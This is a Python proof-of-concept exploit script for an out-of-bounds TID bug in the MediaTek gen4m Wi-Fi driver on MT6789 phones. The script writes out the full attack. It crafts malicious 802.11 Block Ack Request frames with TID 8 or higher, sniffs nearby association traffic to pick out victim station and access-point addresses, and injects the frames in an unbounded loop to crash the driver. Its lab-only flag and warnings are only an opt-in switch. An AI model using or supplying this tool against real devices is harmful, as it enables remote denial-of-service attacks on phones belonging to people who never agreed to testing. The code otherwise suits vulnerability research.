#!/usr/bin/env python3
"""
Lab-only PoC for the MediaTek gen4m BAR TID bounds UBSAN trap.

Target: wlan_drv_gen4m_6789.ko (build 8c1d8558...), Redmi tanzanite / MT6789.
Bug:
  qmProcessBarFrame            @ 0x64ac0
    -> qmHandleRxReorderWinShift @ 0x64bd4
       0x64c30 cmp w9, #8
       0x64c34 b.hs 0x64dbc -> brk #0x5512

An 802.11 Block Ack Request (BAR) control frame has a 4-bit TID field in
BAR Control (bits 12..15, range 0..15).  The driver does not reject TID >= 8
before indexing STA_RECORD.aprRxReorderParamRefTbl[CFG_RX_MAX_BA_TID_NUM]
(8 entries).  The compiler-inserted UBSAN bounds trap executes brk #0x5512.

Precondition:
  The BAR Transmitter Address (TA) must match an active, pairwise WTBL entry
  so that qmProcessBarFrame resolves it to an in-use STA_RECORD.
  * Client topology: victim is a STA associated to a local AP.
      BAR RA = victim STA MAC, TA = AP BSSID.
  * SoftAP topology: victim is an AP with an associated client.
      BAR RA = victim AP BSSID, TA = associated client MAC.

SAFETY / AUTHORIZATION:
  * Use ONLY with a disposable test device/backup and an isolated local RF lab.
  * NEVER run against the primary phone or in an external network environment.
  * The tool requires --lab-only to configure an adapter or transmit.
"""
import argparse
import os
import re
import signal
import struct
import subprocess
import sys
import threading
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import rnr_poc as common  # noqa: E402
import rnr_dos_poc as gen   # noqa: E402


MAC_RE = re.compile(r"^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$")


def normalize_mac(mac, label="MAC"):
    if not mac or not MAC_RE.match(mac.strip()):
        raise SystemExit(f"[-] Invalid {label}: {mac!r} (expected 02:00:00:00:00:01)")
    return mac.strip().lower()


def mac_bytes(mac):
    return bytes.fromhex(mac.replace(":", ""))


def auto_int(value):
    return int(value, 0)


def build_bar_frame(ra, ta, tid=8, ssn=0):
    """Build an exact 20-byte 802.11 Block Ack Request control frame.

    Layout:
      0x00  Frame Control = 0x0084 (type=1 control, subtype=8 BAR)
      0x02  Duration/ID   = 0
      0x04  RA            = 6 bytes
      0x0a  TA            = 6 bytes
      0x10  BAR Control   = 2 bytes (TID in bits 12..15)
      0x12  BAR Info      = 2 bytes (Starting Sequence Number in bits 4..15)
    """
    if not 0 <= tid <= 15:
        raise ValueError("TID must be 0..15")
    if not 0 <= ssn <= 0xfff:
        raise ValueError("SSN must be 0..4095")

    fc = struct.pack("<H", 0x0084)
    dur = b"\x00\x00"
    bar_ctrl = (tid & 0xF) << 12
    bar_info = ((ssn & 0xFFF) << 4) & 0xFFFF
    frame = (fc + dur + mac_bytes(ra) + mac_bytes(ta) +
             struct.pack("<HH", bar_ctrl, bar_info))
    assert len(frame) == 20
    return frame


def describe_bar(frame):
    ra = ":".join(f"{b:02x}" for b in frame[4:10])
    ta = ":".join(f"{b:02x}" for b in frame[10:16])
    bar_ctrl = int.from_bytes(frame[16:18], "little")
    bar_info = int.from_bytes(frame[18:20], "little")
    return {
        "length": len(frame),
        "fc": f"0x{int.from_bytes(frame[0:2], 'little'):04x}",
        "ra": ra,
        "ta": ta,
        "bar_ctrl": f"0x{bar_ctrl:04x}",
        "tid": (bar_ctrl >> 12) & 0xF,
        "bar_info": f"0x{bar_info:04x}",
        "ssn": (bar_info >> 4) & 0xFFF,
        "hex": frame.hex(),
    }


def write_bar_pcap(out, channel, ra, ta, tid, ssn, repeat):
    try:
        from scapy.all import RadioTap, Raw, wrpcap
    except ImportError as e:
        raise SystemExit(f"[-] scapy is required: {e}")

    frame = build_bar_frame(ra, ta, tid, ssn)
    info = describe_bar(frame)
    freq = gen.freq_for_channel(channel)

    # Rate=2 means 1.0 Mb/s in radiotap 500 kbps units; control frames are
    # conventionally sent at the lowest basic rate.
    radiotap = RadioTap(present="Rate+Channel",
                        Rate=2,
                        ChannelFrequency=freq,
                        ChannelFlags=0x00A0)
    pkt = radiotap / Raw(frame)
    os.makedirs(os.path.dirname(os.path.abspath(out)), exist_ok=True)
    wrpcap(out, [pkt] * max(1, repeat))

    print(f"[+] BAR frame ({info['length']} bytes): {info['hex']}")
    print(f"    FC={info['fc']}  RA={info['ra']}  TA={info['ta']}")
    print(f"    BAR Control={info['bar_ctrl']}  TID={info['tid']}  "
          f"BAR Info={info['bar_info']}  SSN={info['ssn']}")
    if tid >= 8:
        print(f"    [TRIGGER] TID {tid} >= CFG_RX_MAX_BA_TID_NUM (8): "
              f"target path reaches cmp w9,#8 -> brk #0x5512")
    else:
        print(f"    [CONTROL] TID {tid} < 8: no UBSAN bounds trap expected")
    print(f"[+] Wrote {max(1, repeat)} frames to {out} "
          f"(channel {channel} / {freq} MHz)")
    return info


def get_ap_bssid(ap_iface):
    info = common.run(["iw", "dev", ap_iface, "info"]).stdout
    for line in info.splitlines():
        line = line.strip()
        if line.startswith("addr "):
            return normalize_mac(line.split()[1], "AP BSSID")
    return None


def get_ap_stations(ap_iface):
    out = common.run(["iw", "dev", ap_iface, "station", "dump"]).stdout
    stations = []
    for line in out.splitlines():
        line = line.strip()
        if line.startswith("Station "):
            mac = line.split()[1].lower()
            if MAC_RE.match(mac) and mac not in stations:
                stations.append(mac)
    return stations


def discover_from_ap(ap_iface, auto_select):
    bssid = get_ap_bssid(ap_iface)
    if not bssid:
        raise SystemExit(f"[-] Could not read AP BSSID from {ap_iface}.")
    stations = get_ap_stations(ap_iface)
    if not stations:
        raise SystemExit(
            f"[-] No associated stations on {ap_iface}.\\n"
            f"    Connect the disposable victim to the local AP first and "
            f"retry.\\n"
            f"    Check with: iw dev {ap_iface} station dump")

    print(f"[*] Local AP {ap_iface} BSSID: {bssid}")
    print("[*] Associated station candidates:")
    for i, sta in enumerate(stations, 1):
        print(f"    {i}) {sta}")

    if auto_select or len(stations) == 1:
        sta = stations[0]
    else:
        if not sys.stdin.isatty():
            raise SystemExit("[-] Multiple stations: use --auto-select or pass "
                             "--ra/--ta explicitly.")
        while True:
            c = input(f"Select station index [1-{len(stations)}]: ").strip()
            try:
                idx = int(c)
                if 1 <= idx <= len(stations):
                    sta = stations[idx - 1]
                    break
            except ValueError:
                pass
            print("Invalid selection.")

    # Client topology: victim is the associated STA.
    return sta, bssid


def sniff_peer_pairs(iface, timeout, auto_select):
    """Capture association/data frames and collect (STA, BSSID) pairs."""
    try:
        from scapy.all import AsyncSniffer, Dot11, RadioTap
    except ImportError as e:
        raise SystemExit(f"[-] scapy is required: {e}")

    pairs = {}
    lock = threading.Lock()
    seen_first = set()

    def on_pkt(pkt):
        if not pkt.haslayer(Dot11):
            return
        d = pkt[Dot11]
        try:
            fc = int.from_bytes(bytes(d)[:2], "little")
        except Exception:
            return
        ftype = (fc >> 2) & 0x3
        subtype = (fc >> 4) & 0xF
        tods = (fc >> 8) & 0x1
        fromds = (fc >> 9) & 0x1

        sta = bssid = None
        if ftype == 0 and subtype in (0, 2):          # Assoc/Reassoc Req
            sta, bssid = d.addr2, d.addr1
        elif ftype == 0 and subtype in (1, 3):        # Assoc/Reassoc Resp
            sta, bssid = d.addr1, d.addr2
        elif ftype == 2 and tods and not fromds:      # STA -> AP data
            sta, bssid = d.addr2, d.addr1
        elif ftype == 2 and fromds and not tods:      # AP -> STA data
            sta, bssid = d.addr1, d.addr2
        else:
            return

        if not sta or not bssid:
            return
        sta = sta.lower()
        bssid = bssid.lower()
        if not (MAC_RE.match(sta) and MAC_RE.match(bssid)):
            return
        if not common.valid_unicast_mac(sta) or not common.valid_unicast_mac(bssid):
            return

        rssi = None
        if pkt.haslayer(RadioTap):
            try:
                rssi = int(pkt[RadioTap].dBm_AntSignal)
            except Exception:
                rssi = None

        key = (sta, bssid)
        with lock:
            c = pairs.setdefault(key, {"count": 0, "rssi": None})
            c["count"] += 1
            if rssi is not None:
                c["rssi"] = rssi
            first = key not in seen_first
            if first:
                seen_first.add(key)
        if first:
            r = f"{rssi} dBm" if rssi is not None else "n/a"
            print(f"[sniff] pair STA={sta} BSSID={bssid} RSSI={r}", flush=True)

    print("[*] Make sure the victim is associated and send some traffic or "
          "reconnect it now.", flush=True)
    print(f"[*] Sniffing association/data frames on {iface} for {timeout:.0f}s...",
          flush=True)
    sniffer = AsyncSniffer(iface=iface, store=False, prn=on_pkt)
    try:
        sniffer.start()
        time.sleep(timeout)
    finally:
        try:
            sniffer.stop()
        except Exception:
            pass

    items = sorted(pairs.items(),
                   key=lambda kv: (kv[1]["count"],
                                   kv[1]["rssi"] if kv[1]["rssi"] is not None else -999),
                   reverse=True)
    if not items:
        print("[-] No associated STA/BSSID pairs captured.", file=sys.stderr)
        print("    Reconnect the victim to the local AP while sniffing, or "
              "pass --ra/--ta manually.", file=sys.stderr)
        return None

    print("\n[+] Associated STA/BSSID candidates:")
    print("  #   STA MAC             BSSID               Frames  RSSI")
    for i, ((sta, bssid), c) in enumerate(items, 1):
        rssi = f"{c['rssi']} dBm" if c["rssi"] is not None else "n/a"
        print(f"  {i:<3} {sta:<19} {bssid:<19} {c['count']:<7} {rssi}")

    if auto_select or len(items) == 1:
        return items[0][0]
    if not sys.stdin.isatty():
        raise SystemExit("[-] Multiple pairs and no TTY: use --auto-select or "
                         "pass --ra/--ta.")
    while True:
        c = input(f"Select pair index [1-{len(items)}]: ").strip()
        try:
            idx = int(c)
            if 1 <= idx <= len(items):
                return items[idx - 1][0]
        except ValueError:
            pass
        print("Invalid selection.")


def inject_loop(iface, pcap_path, inter, batches):
    try:
        from scapy.all import rdpcap, sendp
    except ImportError as e:
        raise SystemExit(f"[-] scapy is required: {e}")

    pkts = rdpcap(pcap_path)
    if not pkts:
        raise SystemExit("[-] Generated pcap is empty.")

    stop_requested = threading.Event()

    def _sig_handler(signum, _frame):
        print(f"\n[!] Signal {signum} received; stopping after current batch...",
              flush=True)
        stop_requested.set()

    old_int = signal.signal(signal.SIGINT, _sig_handler)
    old_term = signal.signal(signal.SIGTERM, _sig_handler)

    print(f"[*] Injecting {len(pkts)} BAR frames per batch on {iface} "
          f"at {inter*1000:.1f} ms spacing. Ctrl-C to stop.", flush=True)
    total = 0
    batch = 0
    try:
        while not stop_requested.is_set():
            sendp(pkts, iface=iface, inter=inter, verbose=False)
            batch += 1
            total += len(pkts)
            print(f"[+] batch {batch}: sent {len(pkts)} BARs (total {total})",
                  flush=True)
            if batches > 0 and batch >= batches:
                break
    except KeyboardInterrupt:
        print("\n[!] Injection stopped by user.", flush=True)
    finally:
        signal.signal(signal.SIGINT, old_int)
        signal.signal(signal.SIGTERM, old_term)


def main():
    ap = argparse.ArgumentParser(
        description="Lab-only BAR TID>=8 UBSAN trap PoC "
                    "(qmHandleRxReorderWinShift @ 0x64bd4)")
    ap.add_argument("--lab-only", action="store_true",
                    help="REQUIRED acknowledgement that this is an isolated "
                         "lab with a disposable device only")
    ap.add_argument("--list-interfaces", action="store_true",
                    help="list wireless interfaces and exit")
    ap.add_argument("--iface", help="monitor/injection interface (e.g. wlan0)")
    ap.add_argument("--channel", type=auto_int, default=6,
                    help="2.4/5 GHz channel (default: 6)")
    ap.add_argument("--topology", choices=["client", "softap"],
                    default="client",
                    help="client: victim is associated STA (RA=victim, "
                         "TA=AP); softap: victim is AP (RA=victim AP, "
                         "TA=associated client)")
    ap.add_argument("--ra", help="BAR Receiver Address")
    ap.add_argument("--ta", help="BAR Transmitter Address (must match active "
                                 "pairwise WTBL entry)")
    ap.add_argument("--ap-iface", help="optional host AP interface (e.g. "
                                       "wlp2s0) used to auto-discover the "
                                       "associated victim STA in client mode")
    ap.add_argument("--discover", action="store_true",
                    help="passively sniff association/data frames to discover "
                         "STA/BSSID pairs")
    ap.add_argument("--sniff-timeout", type=float, default=20.0,
                    help="seconds to sniff for STA/BSSID pairs")
    ap.add_argument("--auto-select", action="store_true",
                    help="auto-select the only/first discovered station or pair")
    ap.add_argument("--tid", type=auto_int, default=8,
                    help="BAR TID 0..15 (default: 8; >=8 triggers the UBSAN trap)")
    ap.add_argument("--ssn", type=auto_int, default=0,
                    help="BAR Starting Sequence Number 0..4095 (default: 0)")
    ap.add_argument("--repeat", type=int, default=100,
                    help="frames per pcap/injection batch (default: 100)")
    ap.add_argument("--inter", type=float, default=0.005,
                    help="inter-packet delay in seconds (default: 0.005)")
    ap.add_argument("--batches", type=int, default=0,
                    help="number of batches (0 = infinite)")
    ap.add_argument("--out", default=None,
                    help="output pcap path (default under ../pcaps/generated/)")
    ap.add_argument("--generate-only", action="store_true",
                    help="generate and validate the BAR pcap only")
    ap.add_argument("--unblock-rfkill", action="store_true",
                    help="run 'rfkill unblock wifi' before configuring")
    ap.add_argument("--restore", action="store_true",
                    help="restore injection interface to managed mode on exit")
    args = ap.parse_args()

    print("=" * 72)
    print("MediaTek gen4m BAR TID bounds PoC (lab-only)")
    print("Target: qmProcessBarFrame -> qmHandleRxReorderWinShift @ 0x64bd4")
    print("=" * 72)

    if args.list_interfaces:
        ifaces = common.list_wireless_interfaces()
        print("Wireless interfaces:", ", ".join(ifaces) if ifaces else "(none)")
        return 0

    if not args.lab_only and not args.generate_only:
        print("[!] Refusing to configure/inject without --lab-only.\n"
              "    Use only with a disposable victim and isolated RF lab.\n"
              "    Never run against the primary phone or external networks.",
              file=sys.stderr)
        return 2

    if not 0 <= args.tid <= 15:
        print("[-] --tid must be in 0..15", file=sys.stderr)
        return 2

    if args.out:
        out = args.out
    else:
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        out = os.path.join(root, "pcaps", "generated",
                           f"bar_tid{args.tid}_ch{args.channel}.pcap")

    if args.generate_only:
        if not args.ra or not args.ta:
            print("[-] --generate-only requires --ra and --ta.", file=sys.stderr)
            return 2
        ra = normalize_mac(args.ra, "RA")
        ta = normalize_mac(args.ta, "TA")
        write_bar_pcap(out, args.channel, ra, ta, args.tid, args.ssn,
                       args.repeat)
        print("[*] --generate-only: no interface was modified; nothing sent.")
        return 0

    if not args.iface:
        print("[-] --iface is required for lab injection.", file=sys.stderr)
        return 2
    if args.ap_iface and args.ap_iface == args.iface:
        print("[-] --ap-iface and --iface must be different interfaces.",
              file=sys.stderr)
        return 2

    iface = args.iface
    ra = normalize_mac(args.ra, "RA") if args.ra else None
    ta = normalize_mac(args.ta, "TA") if args.ta else None

    print(f"[*] Injection interface: {iface}")
    common.check_monitor_support(iface)
    common.configure_interface(iface, args.channel,
                               unblock_rfkill=args.unblock_rfkill)

    try:
        if bool(ra) != bool(ta):
            raise SystemExit("[-] Provide both --ra and --ta, or neither.")
        if not ra:
            if args.ap_iface:
                if args.topology != "client":
                    raise SystemExit(
                        "[-] --ap-iface discovery is for client topology "
                        "(victim STA associated to host AP).")
                sta, bssid = discover_from_ap(args.ap_iface, args.auto_select)
                ra, ta = sta, bssid
            elif args.discover:
                pair = sniff_peer_pairs(iface, args.sniff_timeout,
                                        args.auto_select)
                if not pair:
                    raise SystemExit("[-] Discovery failed; aborting.")
                sta, bssid = pair
                if args.topology == "client":
                    ra, ta = sta, bssid
                else:
                    ra, ta = bssid, sta
            else:
                raise SystemExit(
                    "[-] No RA/TA supplied.\\n"
                    "    Option A (host AP): --ap-iface wlp2s0 --auto-select\\n"
                    "    Option B (sniff):    --discover --auto-select\\n"
                    "    Option C (manual):   --ra <STA_OR_AP> --ta <AP_OR_STA>")

        print(f"[*] Topology: {args.topology}")
        print(f"[*] BAR RA={ra}  TA={ta}  TID={args.tid}  SSN={args.ssn}")
        if args.tid < 8:
            print("[*] Control mode (TID < 8): no UBSAN trap expected.")
        else:
            print("[!] Trigger mode: TID >= 8. On a vulnerable, associated "
                  "victim this should execute brk #0x5512 in "
                  "qmHandleRxReorderWinShift.", flush=True)

        write_bar_pcap(out, args.channel, ra, ta, args.tid, args.ssn,
                       args.repeat)

        inject_loop(iface, out, args.inter, args.batches)
    finally:
        if args.restore:
            common.restore_interface(iface)
        else:
            print(f"[*] {iface} left in monitor mode. Restore with:\\n"
                  f"    sudo ip link set {iface} down\\n"
                  f"    sudo iw dev {iface} set type managed\\n"
                  f"    sudo ip link set {iface} up", flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
